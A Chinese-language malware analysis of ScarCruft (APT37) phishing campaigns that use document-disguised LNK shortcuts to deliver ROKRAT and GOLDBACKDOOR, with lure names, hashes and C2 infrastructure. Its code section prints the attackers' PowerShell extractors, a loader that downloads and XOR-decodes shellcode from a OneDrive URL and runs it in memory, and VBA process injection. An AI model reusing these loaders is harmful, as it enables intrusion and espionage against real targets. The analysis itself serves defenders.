# [APT] ScarCruft冒充官员记者投递伪装Word图标LNK诱导双击窃密

* **攻击类型**：APT 鱼叉钓鱼与大型 LNK 快捷方式（EmbedExeLnk）载荷投递（冒充前情报官员与涉朝新闻门户 · Microsoft Word/PDF/HWP 图标及文档备注伪装 · 释放诱饵文档掩盖恶意后台执行）
* **活跃时间与地区**：2022 年 4 月由 NK News 与 Stairwell 率先披露 `GOLDBACKDOOR` 针对涉朝记者攻击；Check Point Research 进一步追踪 2022 年 7 月（与微软默认禁用不可信来源宏同月）至 2023 年 4 月 19 日多波次行动，并于 2023 年 5 月 1 日发布完整链条报告 · 韩国政府部门、国会议员/委员会相关人员、涉朝记者、外交研究机构、脱北者、活动人士以及涉利比亚油气能源项目的韩国咨询企业
* **涉事软件与样本**：
  * 威胁行为体：`ScarCruft`（又名 `APT37`、`Ricochet Chollima`、`InkySquid`、`RedEyes`、`Reaper`）
  * 恶意家族与载体：`GOLDBACKDOOR`（PE 后门，与 `BLUELIGHT` 存在技术重叠）、`ROKRAT`（又名 `DOGCALL`，多平台云端 C2 远控，亦含 `Amadey` 商业木马关联分支 `mfc100.dll`）、伪装文档图标的超大 `.lnk` 快捷方式（基于 `EmbedExeLnk` 思路，大小达 5 MB 至近 50 MB）、携带宏的 `.doc`（`사례비_지급의뢰서.doc`、`질문지.doc`）
  * 仿冒下载域名与 C2 云盘设施：`link[.]b4a[.]app`、`docx1[.]b4a[.]app`、`naver-file[.]com`、`nate-download[.]com`、`daum-store[.]com`、`naver-storage[.]com`；云存储 C2 包括 `pCloud`、`Yandex Cloud`、`Dropbox`、`OneDrive`（`api.onedrive.com/v1.0/shares/...`、`1drv.com`）
  * 完整样本 SHA-256 哈希（源自 Check Point Research IOC）：
    * `(0722)상임위원회 및 상설특별위원회 위원 명단(최종).zip`：`1c5b9409243bfb81a5924881cc05f63a301a3a7ce214830c7a83aeb2485cc5c3`
    * `(0722)상임위원회 및 상설특별위원회 위원 명단(최종).lnk`：`cb4c7037c7620e4ce3f8f43161b0ec67018c09e71ae4cea3018104153fbed286`
    * `202207221.bat`：`240e7bd805bd7f2d17217dd4cebc03ac37ee60b7fb1264655cfd087749db647a`
    * `사례비_지급의뢰서.doc`：`12ecabf01508c40cfea1ebc3958214751acfb1cd79a5bf2a4b42ebf172d7381b`
    * `projects in Libya.zip`：`00d88009fa50bfab849593291cce20f8b2f2e2cf2428d9728e06c69fced55ed5`
    * `Pipelines Profile (Elfeel- Sharara-Mellitah + Wafa – Mellitah).lnk`：`6753933cd54e4eba497c48d63c7418a8946b4b6c44170105d489d29f1fe11494`
    * `230130.bat`：`732fca9be66ba2c40c5d05845540207b9e1480e609d767aff63895bf49d33a81`
    * `securityMail (1).zip`：`eb03f8b8e41b3ad27ccdecb092111e2c3c010436ad59add42755e2af04762b67`
    * `securityMail_1031.html.lnk`：`050c65d45e5f21018aa940f0188c4aa1318ac3df865d901f8643ed7ce4a4b52c`
    * `securityMail_1101.html.lnk`：`5a3f1d14b9cc4890db64fbc41818d7039f25b0120574dcdec4e20d13e6b2740c`
    * `27868.bat`：`c4029a2f1d0c07ae2b388b5a4076fba41e57af0dd0d2d0f86844464f22d63861`
    * `11702.zip` / `17399.zip`：`9a4c61cdf0e291dc364c568aa161f744f59065efeafc72a3f892e12cbf88fc5b`
    * `mfc100.dll`：`0e926d8b6fbf6f14a2a19d4d4af843253f9f5f6de337956a12dde279f3321d78`
    * ISO 镜像文件（2023 年 4 月外交诱饵）：`6234ef67435dfcb65bd661b5f3bb0b77b82fe6cdd2109b6dfb9dea1b65a17d5d`
    * `북 외교관 선발파견 및 해외공관.lnk`：`479894be4c5dec0992ad3c5b21fb1423643996d80d59dcca76386bb325dc811e`
    * `북한외교정책결정과정.lnk`：`c5c05f9df89fc803884fed2bd20a3824eae95eeb34a1827bf5210e4ac17beadd`
    * `230401.bat` / `230402.bat`：`70f9216f0c5badb24120f74270dbbc5100b07c4fc6eb45f6652b00882290a73c`
    * `질문지.doc`：`3252345b2640efc44cdd98667dbd25806ee2316d1e01eec488fd678e885aa960`
    * 未具名 LNK 文件 1 / 2（2023 年 4 月行政学会研讨会诱饵）：`1e0b5d6b85fca648061fdaf2830c5a90248519e81e78122467c29beeb78daa1e`、`f92297c4efabba98befeb992a009462d1aba6f3c3a11210a7c054ff5377f0753`
    * `230415.bat`：`06431a5d8f6262cc3db39d911a920f793fa6c648be94daf789c11cc5514d0c3d`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：冒充可信人物发送高拟真鱼叉邮件与仿冒门户链接

* **行为序列与强迫交互**：
  1. **2022 年 4 月涉朝记者定投（GOLDBACKDOOR）**：据 NK News 与 Stairwell 披露，ScarCruft 盗用一名韩国前情报官员的个人电子邮箱向报道朝鲜新闻的记者发送鱼叉钓鱼邮件，邮件内附带远程服务器下载链接，该服务器专门仿冒关注朝鲜事务的新闻门户站点（NK News）。
  2. **2022 年 7 月至 2023 年 4 月多波次演化（ROKRAT / Amadey）**：微软于 2022 年 7 月起默认拦截不可信来源 Office 宏后，同一组织迅速将主流投递载体转向 ZIP/ISO 压缩包内嵌 LNK，并紧跟韩国政经热点快速武器化——例如 2022 年 7 月韩国国会常任委员会名单公布仅一天内即将其打包为 `(0722)상임위원회 및 상설특별위원회 위원 명단(최종).zip`；2023 年 2 月针对韩国咨询公司 Tundrabiz 与利比亚能源项目投递 `projects in Libya.zip`；2023 年 4 月投递含朝鲜外交与对朝政策文件的 ISO 镜像，以及 4 月 19 日伪造韩国行政学会（KAPA）研讨会日程与 Zoom 链接的诱饵。
  3. 同步保留部分传统 `.doc` 宏诱饵（如 2022 年 12 月面向统一部相关场景的 `사례비_지급의뢰서.doc`）。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 2022 年 4 月行动中，攻击者盗用一名韩国前情报官员的个人邮箱发送诱饵邮件，诱导涉朝记者点击链接前往高仿朝鲜新闻门户网站下载 ZIP 压缩包。
> * 2022 年 7 月至 2023 年 4 月多起变体分别以最新公开的韩国国会常任及特别委员会委员名单、利比亚石油管道项目协议、前朝鲜驻非外交官署名外交政策文稿、韩国行政学会 2023 年 4 月 29 日研讨会邀请（附 Zoom 会议链接与议程）、统一部讲课/劳务费支付申请表等切身业务主题作为邮件或档案名诱饵。

#### 阶段 2：解压后以 Word 图标、文档备注与良性文件掩护诱导双击 LNK

* **行为序列与强迫交互**：
  1. 受害者从仿冒链接或邮件下载并解压 ZIP/ISO 后，在 Windows 资源管理器中看到伪装成正常文档的 `.lnk` 快捷方式文件。由于 Windows 默认隐藏 `.lnk` 扩展名，受害者极难察觉其快捷方式本质。
  2. 在 `GOLDBACKDOOR` 案例中，攻击者将该快捷方式同时设置 Microsoft Word 图标并添加类似 Word 文档的备注信息（comments）。
  3. 在 `projects in Libya.zip` 案例中，包内混入三个真实无害的商业文档（`MFZ Executive Summary Korea.pdf`、`Proposed MOU GTE Korea.docx`、`Proposed MOU GTE Korea.pdf`）以建立信任，同时放置一个体积高达约 42.5 MB 的异常 LNK 文件，伪装为 `Pipelines Profile (Elfeel- Sharara-Mellitah + Wafa - Mellitah).pdf`（在 2023 年 4 月行政学会变体中，两份 LNK 分别因填充不同长度而达 10 MB 与近 50 MB）。
* **真实诱骗原话 / 界面文案**：

> **【诱饵档案与快捷方式伪装文件名】**
> * `"(0722)상임위원회 및 상설특별위원회 위원 명단(최종).zip"`（译：《(0722) 常任委员会及常设特别委员会委员名单（最终版）.zip》）
> * `"projects in Libya.zip"` / `"Pipelines Profile (Elfeel- Sharara-Mellitah + Wafa – Mellitah).pdf"`（混同真实文件 `"MFZ Executive Summary Korea.pdf"` 与 `"Proposed MOU GTE Korea.docx"`）
> * `"북 외교관 선발파견 및 해외공관.lnk"`（译：《朝鲜外交官选拔派遣及海外使领馆.lnk》）与 `"북한외교정책결정과정.lnk"`（译：《朝鲜外交政策决策过程.lnk》）
> * `"2023년도 4월 29일 세미나.pdf"`（译：《2023 年 4 月 29 日研讨会.pdf》，内含 Zoom 链接与韩国行政学会会议日程）
> * `"사례비_지급의뢰서.doc"`（译：《劳务费_支付申请书.doc》，正文为请求填写个人及银行账户信息的表格并关联韩国统一部）
> * `"securityMail.zip"` / `"securityMail_1031.html.lnk"`（解压打开高仿韩国 Kakao Bank 登录页面的 HTML 诱饵）
>
> **【原文转述话术】**
> * Stairwell 报告指出，攻击者使用 Microsoft Word 图标并添加近似 Word 文档的备注字段，将该快捷方式伪装成正常办公文档诱导记者双击。

#### 阶段 3：双击瞬间弹出真实诱饵文档掩盖异常，后台静默释放并注入内存

* **行为序列与强迫交互**：
  1. 受害者双击伪装快捷方式后，LNK 命令行启动 `PowerShell`，按照固定字节偏移量从 `.lnk` 文件自身尾部剥离并写出正常 PDF、HWP 或 HTML 诱饵文档至 `%TEMP%` 目录并立即调用默认程序打开，使受害者在前台屏幕看到正常的国会名单、2005 年 Enppi 利比亚油管报告、外交文章、研讨会通知或银行登录页面。
  2. 与此同时，同一条 PowerShell 命令从 LNK 另一偏移段提取批处理脚本（如 `230130.bat`、`230401.bat`、`27868.bat`）落地执行。
  3. 批处理脚本拉起隐藏的 `PowerShell` 实例，附带特定 User-Agent（`connnecting...`）从 OneDrive API 下载加密载荷，以载荷首字节为密钥对后续字节逐字节异或解密，随后通过 `GlobalAlloc`、`VirtualProtect`（`0x40` 可读可写可执行）与 `CreateThread` 将 Shellcode 直接反射注入 `powershell.exe` 内存执行，再以 4 字节 XOR 密钥解码最终载荷（`GOLDBACKDOOR` 或 `ROKRAT`）；若为传统宏文档分支（`사례비_지급의뢰서.doc`），启用宏后会修改 `AccessVBOM` 注册表键并在内存中动态写入第二段 VBA，向 `notepad.exe`（或 2023 年 4 月样本中的 `mspaint.exe`）远程注入下载器 Shellcode。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段新增界面文案（前台仅展示上述第 2 阶段诱饵正文）。

#### 阶段 4：云端 C2 加密远控、宿主指纹采集与情报窃密

* **行为序列与强迫交互**：
  1. `GOLDBACKDOOR` 作为 PE 后门驻留后，从远程服务器接收指令，支持文件上传下载、文件记录与远程自我卸载。
  2. `ROKRAT` 在内存运行后首先调用 `CollectMachineData` 采集系统指纹（`IsWow64Process`、用户名、计算机名、当前宿主进程完整路径以确认是否运行于 `powershell.exe`/`notepad.exe`、VMware Tools `vmtoolsd.exe` 版本、`SMBiosData` 与 BIOS 版本、`C:\Windows` 写权限），并检测 `IsDebuggerPresent` 与 `360Tray.exe`（若存在 360 安全卫士进程则将 Shellcode 超时等待从 24 秒翻倍至 48 秒）及清理旧版韩文办公软件利用残留进程 `gbb.exe` / `gswin32c.exe`。
  3. `ROKRAT` 持续截取屏幕图像保存为 `%TEMP%\<16 hex digits>.tmp`，连同进程列表、系统信息及随机生成密钥一并经四字节 XOR（魔数头 `0xBAADFEDE`）、AES-CBC 及硬编码 RSA 公钥三层加密后，伪装成 `.mp3` 文件上传至 `pCloud`（主用）或 `Yandex Cloud` / `Dropbox` 合法网盘 API，继而轮询云端文件夹下发的单字符指令实施全盘文件遍历、文档/录音定向窃取（`doc`/`xls`/`ppt`/`txt`/`m4a`/`amr`/`pdf`/`hwp`）、命令执行或清理抹痕。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **LNK 内部 PowerShell 提取诱饵文档与 BAT 脚本代码（Check Point Research — `Projects in Libya`）**：
  ```powershell
  $dirPath = Get-Location; if($dirPath -Match 'System32' -or $dirPath -Match 'Program Files') {$dirPath = 'C:\Users\admin\AppData\Local\Temp'}; $lnkpath = Get-ChildItem -Path $dirPath -Recurse *.lnk | where-object {$_.length -eq 0x0002A8F60E} | Select-Object -ExpandProperty FullName; $pdfFile = gc $lnkpath -Encoding Byte -TotalCount 03568692 -ReadCount 03568692; $pdfPath = 'C:\Users\admin\AppData\Local\Temp\230130.pdf'; sc $pdfPath ([byte[]]($pdfFile | select -Skip 003388)) -Encoding Byte; & $pdfPath; $exeFile = gc $lnkpath -Encoding Byte -TotalCount 03571940 -ReadCount 03571940; $exePath = 'C:\Users\admin\AppData\Local\Temp\230130.bat'; sc $exePath ([byte[]]($exeFile | select -Skip 03568692)) -Encoding Byte; & $exePath;
  ```
* **BAT 脚本调用 PowerShell 从 OneDrive 下载、单字节 XOR 解密并内存线程执行载荷**：
  ```powershell
  [Net.ServicePointManager]::SecurityProtocol=[Enum]::ToObject([Net.SecurityProtocolType], 3072)
  $aa='[DllImport("kernel32.dll")]public static extern IntPtr GlobalAlloc(uint b,uint c);'
  $b=Add-Type -MemberDefinition $aa -Name "AAA"  -PassThru
  $abab = '[DllImport("kernel32.dll")]public static extern bool VirtualProtect(IntPtr a,uint b,uint c,out IntPtr d);'
  $aab=Add-Type -MemberDefinition $abab -Name "AAB" -PassThru
  $c = New-Object System.Net.WebClient
  $d="https://api.onedrive.com/v1.0/shares/u!aHR0cHM6Ly8xZHJ2Lm1zL3UvcyFBalFOTHZFRV9DVU9iUFdnLXhPZG8xRXFYckU_ZT1BM1QwV2Q/root/content"
  $bb='[DllImport("kernel32.dll")]public static extern IntPtr CreateThread(IntPtr a,uint b,IntPtr c,IntPtr d,uint e,IntPtr f);'
  $ccc=Add-Type -MemberDefinition $bb -Name "BBB" -PassThru
  $ddd='[DllImport("kernel32.dll")]public static extern IntPtr WaitForSingleObject(IntPtr a,uint b);'
  $fff=Add-Type -MemberDefinition $ddd -Name "DDD" -PassThru
  $e=112

  do {
      try {
          $c.Headers["user-agent"] = "connnecting..."
          $xmpw4=$c.DownloadData($d)
          $x0 = $b::GlobalAlloc(0x0040, $xmpw4.Length+0x100)
          $old = 0
          $aab::VirtualProtect($x0, $xmpw4.Length+0x100, 0x40, [ref]$old)
          for ($h = 1; $h -lt $xmpw4.Length; $h++)
          {   [System.Runtime.InteropServices.Marshal]::WriteByte($x0, $h-1, ($xmpw4[$h] -bxor $xmpw4[0]) ) }
          try {   throw 1 }
          catch {
              $handle=$ccc::CreateThread(0,0,$x0,0,0,0)
              $fff::WaitForSingleObject($handle, 500*1000) }
          $e=222 }
      catch   {
          sleep 11
          $e=112 }
  } while($e -eq 112)
  ```
* **平行分支：伪装 `Kakao Bank` 诱饵投放 `Amadey` DLL (`mfc100.dll`) 与传统 Word 宏注入 `notepad.exe` 片段**：
  ```powershell
  $dirPath = Get-Location;$lnkpath = Get-ChildItem -Path $dirPath -Recurse *.lnk | where-object {$_.length -eq 0x0000472484} | Select-Object -ExpandProperty FullName;if($lnkpath.length -eq 0) {$dirPath = "$env:temp";$lnkpath = Get-ChildItem -Path $dirPath -Recurse *.lnk | where-object {$_.length -eq 0x0000472484} | Select-Object -ExpandProperty FullName;};$pdfFile = gc $lnkpath -Encoding Byte -TotalCount 00090300 -ReadCount 00090300;$pdfPath = "$env:temp\securityMail_1031.html"; sc $pdfPath ([byte[]]($pdfFile | select -Skip 004386)) -Encoding Byte; & $pdfPath;$exeFile = gc $lnkpath -Encoding Byte -TotalCount 04662404 -ReadCount 04662404;$exePath="$env:public\11702.zip";sc $exePath ([byte[]]($exeFile | select -Skip 00090300)) -Encoding Byte;$shell = new-object -com shell.application;$zip = $shell.Namespace($exePath);if($zip.items().count -gt 0){$executemodule = $env:public + '\' + $zip.items().item(0).name;$shell.Namespace($env:public).CopyHere($zip.items().item(0), 1044) | out-null; remove-item -path $exePath -force;$batPath="$env:public\27868.bat";$cmdline="rundll32.exe `"$executemodule`",Run`r`ndel /f /q %0";sc $batPath $cmdline;start-process -filepath $batPath -windowstyle hidden;}
  ```
  ```vba
  #If Win64 Then
      Dim FSO As Object
      Set FSO = CreateObject("Scripting.FileSystemObject")
      Dim windowsDir As String
      windowsDir = FSO.GetSpecialFolder(0)
      windowsDir = windowsDir & "\SysWOW64\notepad.exe"
      ReturnValue = CreateProcessA(0, windowsDir, 0, 0, False, 0, 0, 0, start, proc)
  #Else
      ReturnValue = CreateProcessA(0, "notepad.exe", 0, 0, False, 0, 0, 0, start, proc)
  #End If
  PID = proc.dwProcessID
  If PID Then hTargetProcHandle = OpenProcess(PROCESS_ALL_ACCESS, False, PID) Else Exit Sub
  dwCodeLen = &H800
  shellAddr = VirtualAllocEx(hTargetProcHandle, ByVal 0, dwCodeLen, &H3000, PAGE_EXECUTE_READWRITE)
  ...
  resultWriteProcess = WriteProcessMemory(hTargetProcHandle, shellAddr, hGlobalMemory, UBound(src_str) + 1, ret)
  hThread = CreateRemoteThread(hTargetProcHandle, ByVal 0, 0, shellAddr, 0, 0, 0)
  ```
* **`ROKRAT` 进程名哈希算法（DJB2 变体）与指令 `1–4` 信息采集脚本**：
  ```python
  def calculate_hash(process_name):
      hash_value = 5381  # Initial value
      for current_char in process_name.upper():
          hash_value = ord(current_char) + 33 * hash_value
      return hash_value & 0xFFFFFFFF  # Return as 32-bit integer
  ```
  * 云端指令表：`0` 停止采集；`1, 2` 下载 URL Shellcode 并 `CreateThread` 执行、输出系统信息至 `%temp%\out.txt`；`3, 4` 切换云令牌并执行生成文件名对应 Shellcode；`5, 6` / `7, 8, 9` 落地执行 `KB400928_doc.exe`；`c` 按类型搜索并回传文件（All / `doc, xls, ppt, txt, m4a, amr, pdf, hwp` / 指定扩展名）；`e` 调用 `cmd.exe`；`h` 遍历磁盘目录至 `%temp%/_.TMP`；`i` 上传设备信息；`d` / `f` 清理 `OfficeBootPower` 注册表 Run 键与启动项脚本；`j/b` 终止会话。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [The Hacker News (citing Stairwell): North Korean Hackers Target Journalists with GOLDBACKDOOR Malware](https://thehackernews.com/2022/04/north-korean-hackers-target-journalists.html)
  * [Check Point Research: Chain Reaction: ROKRAT's Missing Link](https://research.checkpoint.com/2023/chain-reaction-rokrats-missing-link)
